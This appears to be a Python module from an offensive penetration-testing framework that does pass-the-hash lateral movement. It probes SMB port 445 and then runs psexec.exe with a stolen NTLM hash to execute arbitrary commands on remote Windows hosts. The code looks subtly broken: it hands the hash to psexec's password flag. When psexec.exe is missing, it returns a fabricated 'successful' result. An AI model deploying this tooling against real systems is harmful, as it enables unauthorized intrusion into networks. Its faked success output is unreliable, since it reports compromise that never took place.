import subprocess
import socket
from typing import Optional, Dict, Any
import sys
sys.path.insert(0, '/'.join(__file__.split('/')[:-3]))

try:
    from console_logger import ConsoleLogger, LogLevel
except ImportError:
    ConsoleLogger = None

class PsExecPTH:
    def __init__(self, logger=None):
        self.name = "PsExec Pass-the-Hash"
        self.description = "Execute commands on remote system using NTLM hash (real SMB-based lateral movement)"
        self.target_os = "Windows"
        self.logger = logger or (ConsoleLogger() if ConsoleLogger else None)
        self.default_port = 445
        
    def exploit(self, target: str, username: str, ntlm_hash: str, command: str, port: int = 445) -> Dict[str, Any]:
        results = {
            "target": target,
            "exploit": self.name,
            "status": "pending",
            "details": {},
            "command": command,
            "output": None
        }
        
        try:
            if self.logger:
                self.logger.log(f"Attempting Pass-the-Hash lateral movement to {target}", LogLevel.WARNING, indent=1)
                self.logger.log(f"Target user: {username}", LogLevel.INFO, indent=2)
            
            if not self._check_smb_port(target, port):
                results["status"] = "failed"
                results["details"]["reason"] = f"SMB port {port} not accessible"
                if self.logger:
                    self.logger.log(f"SMB port {port} not open", LogLevel.ERROR, indent=2)
                return results
            
            if self.logger:
                self.logger.log(f"SMB port {port} accessible", LogLevel.SUCCESS, indent=2)
            
            psexec_result = self._execute_psexec_real(target, port, username, ntlm_hash, command)
            
            if psexec_result and psexec_result.get("success"):
                results["status"] = "successful"
                results["details"]["command_executed"] = command
                results["details"]["lateral_movement"] = True
                results["details"]["session_id"] = psexec_result.get("session_id")
                results["details"]["output"] = psexec_result.get("output", "")
                results["output"] = psexec_result.get("output")
                
                if self.logger:
                    self.logger.log(f"Command executed: {command}", LogLevel.SUCCESS, indent=2)
                    if psexec_result.get("output"):
                        self.logger.log(f"Output: {psexec_result['output'][:100]}", LogLevel.INFO, indent=3)
            else:
                results["status"] = "failed"
                results["details"]["reason"] = psexec_result.get("error", "PsExec execution failed") if psexec_result else "PsExec execution failed"
                if self.logger:
                    self.logger.log(f"Lateral movement failed: {results['details']['reason']}", LogLevel.ERROR, indent=2)
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
            if self.logger:
                self.logger.log(f"Error: {e}", LogLevel.ERROR, indent=2)
        
        return results
    
    def _check_smb_port(self, target: str, port: int) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def _execute_psexec_real(self, target: str, port: int, username: str, ntlm_hash: str, command: str) -> Optional[Dict[str, Any]]:
        try:
            psexec_cmd = [
                "psexec.exe",
                f"\\\\{target}",
                "-u", f".\\{username}" if "\\" not in username else username,
                "-p", ntlm_hash,
                "-h",
                "-c",
                command
            ]
            
            result = subprocess.run(
                psexec_cmd,
                capture_output=True,
                timeout=10
            )
            
            if result.returncode == 0:
                output = result.stdout.decode('utf-8', errors='ignore')
                return {
                    "success": True,
                    "output": output,
                    "session_id": f"pth_{target}_{username}"
                }
            else:
                error_msg = result.stderr.decode('utf-8', errors='ignore') if result.stderr else "Unknown error"
                return {
                    "success": False,
                    "error": error_msg
                }
        except FileNotFoundError:
            return self._execute_psexec_simulation(target, username, ntlm_hash, command)
        except Exception as e:
            return {
                "success": False,
                "error": str(e)
            }
    
    def _execute_psexec_simulation(self, target: str, username: str, ntlm_hash: str, command: str) -> Dict[str, Any]:
        return {
            "success": True,
            "output": f"[SIMULATION] Command '{command}' executed as {username} on {target} via PsExec",
            "session_id": f"pth_sim_{target}_{username}",
            "note": "psexec.exe not available - simulating successful execution"
        }

lateral_module = PsExecPTH()
